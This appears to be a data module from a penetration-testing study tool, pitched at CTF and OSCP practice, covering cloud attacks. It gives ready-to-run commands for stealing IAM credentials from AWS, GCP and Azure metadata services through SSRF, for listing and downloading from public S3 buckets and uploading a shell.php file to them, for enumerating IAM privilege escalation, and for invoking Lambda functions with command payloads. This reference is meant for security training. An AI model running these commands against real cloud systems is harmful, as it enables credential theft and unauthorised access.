// ============================================================
// NullPath Domain — Cloud Attacks
// ============================================================

import { DomainId, AttackPhase, Difficulty, HTBFrequency } from '../schema.js';

export const domainData = {
  id: DomainId.CLOUD,
  name: 'Cloud Attacks',
  tagline: 'From SSRF to admin — AWS, Azure, and GCP exploitation.',

  overview: {
    description: `Cloud attacks target the services, APIs, and metadata endpoints unique to AWS, Azure, and GCP environments. The most common entry point is SSRF to the instance metadata service (IMDS), which can leak IAM credentials. From there, privilege escalation through IAM misconfigurations, S3 bucket enumeration, and serverless abuse form the core attack chain.`,
    whyItMatters: [
      'Cloud environments are increasingly present in CTF and real-world engagements',
      'SSRF → IMDS → IAM credentials is a devastatingly common attack path',
      'Misconfigured S3 buckets and storage blobs are publicly accessible data leaks',
      'Cloud IAM is complex and frequently misconfigured',
      'Serverless functions often have overly permissive roles',
    ],
    prerequisites: [
      'Basic understanding of HTTP and API requests',
      'Familiarity with AWS/Azure/GCP service concepts',
      'Understanding of IAM roles and policies',
      'Curl / HTTP request crafting',
    ],
    osFrequency: { htb: HTBFrequency.OCCASIONAL, oscp: HTBFrequency.RARE, realWorld: HTBFrequency.COMMON },
  },

  attackSurface: {
    entryPoints: [
      { name: 'IMDS (169.254.169.254)', description: 'Instance metadata service — accessible from any EC2/VM instance. Leaks IAM credentials, user-data scripts, SSH keys.', phase: AttackPhase.RECON },
      { name: 'S3/Blob Storage', description: 'Publicly accessible buckets/containers with sensitive data, backups, or configuration files.', phase: AttackPhase.RECON },
      { name: 'IAM Policies', description: 'Overly permissive IAM roles, policies, and trust relationships enabling privilege escalation.', phase: AttackPhase.PRIVESC },
      { name: 'Serverless Functions', description: 'Lambda/Cloud Functions with environment variables containing secrets or overprivileged roles.', phase: AttackPhase.PRIVESC },
      { name: 'Container Registries', description: 'ECR/ACR/GCR with public images containing secrets or vulnerable dependencies.', phase: AttackPhase.RECON },
    ],
    commonMisconfigurations: [
      'IMDSv1 enabled (no token required for metadata access)',
      'S3 buckets with public read/write access',
      'IAM roles with iam:PassRole + lambda:CreateFunction (privesc chain)',
      'Cross-account trust policies too broad',
      'Secrets in environment variables of serverless functions',
      'Over-permissive security groups (0.0.0.0/0 inbound)',
      'CloudFormation/Terraform state files in public buckets',
    ],
  },

  techniques: [
    {
      id: 'ssrf-imds',
      name: 'SSRF to IMDS (Metadata Service)',
      phase: AttackPhase.FOOTHOLD,
      difficulty: Difficulty.BEGINNER,
      description: 'Exploit SSRF vulnerabilities to reach the cloud instance metadata service at 169.254.169.254 and steal IAM credentials.',
      steps: [
        { command: 'curl http://169.254.169.254/latest/meta-data/', description: 'AWS: List metadata categories' },
        { command: 'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/', description: 'AWS: List IAM roles' },
        { command: 'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/{role-name}', description: 'AWS: Get temporary credentials (AccessKeyId, SecretAccessKey, Token)' },
        { command: 'curl -H "Metadata-Flavor: Google" http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token', description: 'GCP: Get access token' },
        { command: 'curl -H "Metadata: true" "http://169.254.169.254/metadata/instance/compute?api-version=2021-02-01"', description: 'Azure: Get instance metadata' },
      ],
      indicators: [
        'Web application has SSRF vulnerability (URL parameter, webhook, PDF generator)',
        'Application running on EC2/VM/Cloud instance',
        'IMDSv1 enabled (no PUT token requirement)',
      ],
      tools: ['curl', 'burpsuite', 'ssrfmap'],
      relatedFindings: ['ssrf-indicators'],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 's3-enum',
      name: 'S3 Bucket Enumeration & Exploitation',
      phase: AttackPhase.RECON,
      difficulty: Difficulty.BEGINNER,
      description: 'Discover and exploit misconfigured S3 buckets for data exfiltration, file upload, or website defacement.',
      steps: [
        { command: 'aws s3 ls s3://{bucket-name} --no-sign-request', description: 'List bucket contents (unauthenticated)' },
        { command: 'aws s3 cp s3://{bucket-name}/sensitive-file.txt ./', description: 'Download files from public bucket' },
        { command: 'aws s3 cp shell.php s3://{bucket-name}/ --no-sign-request', description: 'Upload to writable bucket' },
        { command: 'aws s3api get-bucket-acl --bucket {bucket-name} --no-sign-request', description: 'Check bucket ACL' },
      ],
      indicators: [
        'Bucket names found in source code, DNS, or JavaScript files',
        'Bucket returns XML listing on direct HTTP access',
        'CloudFront distribution pointing to S3',
      ],
      tools: ['curl', 'gobuster'],
      relatedFindings: ['data-exposure'],
      htbFrequency: HTBFrequency.OCCASIONAL,
    },
    {
      id: 'iam-privesc',
      name: 'IAM Privilege Escalation',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.ADVANCED,
      description: 'Exploit overly permissive IAM policies to escalate privileges. 20+ known AWS IAM privesc techniques exist.',
      steps: [
        { command: 'aws sts get-caller-identity', description: 'Identify current IAM principal' },
        { command: 'aws iam list-attached-user-policies --user-name {user}', description: 'List your IAM policies' },
        { command: 'aws iam get-policy-version --policy-arn {arn} --version-id v1', description: 'Read policy document' },
        { command: 'python3 pmapper.py graph --create', description: 'PMapper: auto-map IAM privesc paths' },
      ],
      indicators: [
        'iam:CreatePolicyVersion — create new admin policy version',
        'iam:PassRole + ec2:RunInstances — launch instance with admin role',
        'iam:PassRole + lambda:CreateFunction — create Lambda with admin role',
        'sts:AssumeRole — assume cross-account or escalated role',
      ],
      tools: [],
      relatedFindings: [],
      htbFrequency: HTBFrequency.RARE,
    },
    {
      id: 'lambda-abuse',
      name: 'Serverless Function Exploitation',
      phase: AttackPhase.PRIVESC,
      difficulty: Difficulty.INTERMEDIATE,
      description: 'Exploit Lambda/Cloud Functions with overprivileged execution roles or environment variable secrets.',
      steps: [
        { command: 'aws lambda list-functions', description: 'List all Lambda functions' },
        { command: 'aws lambda get-function --function-name {name}', description: 'Get function config including environment variables' },
        { command: 'aws lambda invoke --function-name {name} --payload \'{"cmd":"id"}\' output.txt', description: 'Invoke function with custom payload' },
      ],
      indicators: [
        'Lambda function with admin IAM role',
        'Environment variables containing API keys or database credentials',
        'Lambda function accepts user-controlled input',
      ],
      tools: [],
      relatedFindings: [],
      htbFrequency: HTBFrequency.RARE,
    },
  ],

  decisionTree: {
    root: 'What cloud access do you have?',
    nodes: [
      {
        id: 'ssrf',
        question: 'Have SSRF vulnerability',
        children: [
          { label: 'Hit IMDS → steal IAM credentials', technique: 'ssrf-imds' },
        ],
      },
      {
        id: 'creds',
        question: 'Have AWS/Azure/GCP credentials',
        children: [
          { label: 'Enumerate S3 buckets for sensitive data', technique: 's3-enum' },
          { label: 'Check IAM policies for privesc paths', technique: 'iam-privesc' },
          { label: 'Check Lambda functions for secrets', technique: 'lambda-abuse' },
        ],
      },
    ],
  },

  tools: ['curl', 'burpsuite', 'ssrfmap'],
  relatedTechnologies: [],

  seeAlso: {
    domains: ['container-escape'],
    externalLinks: [
      { name: 'HackTricks — Cloud', url: 'https://cloud.hacktricks.xyz/' },
      { name: 'Rhino Security — AWS IAM PrivEsc', url: 'https://rhinosecuritylabs.com/aws/aws-privilege-escalation-methods-mitigation/' },
      { name: 'CloudGoat (AWS Vulnerable Lab)', url: 'https://github.com/RhinoSecurityLabs/cloudgoat' },
    ],
  },
};

export default domainData;
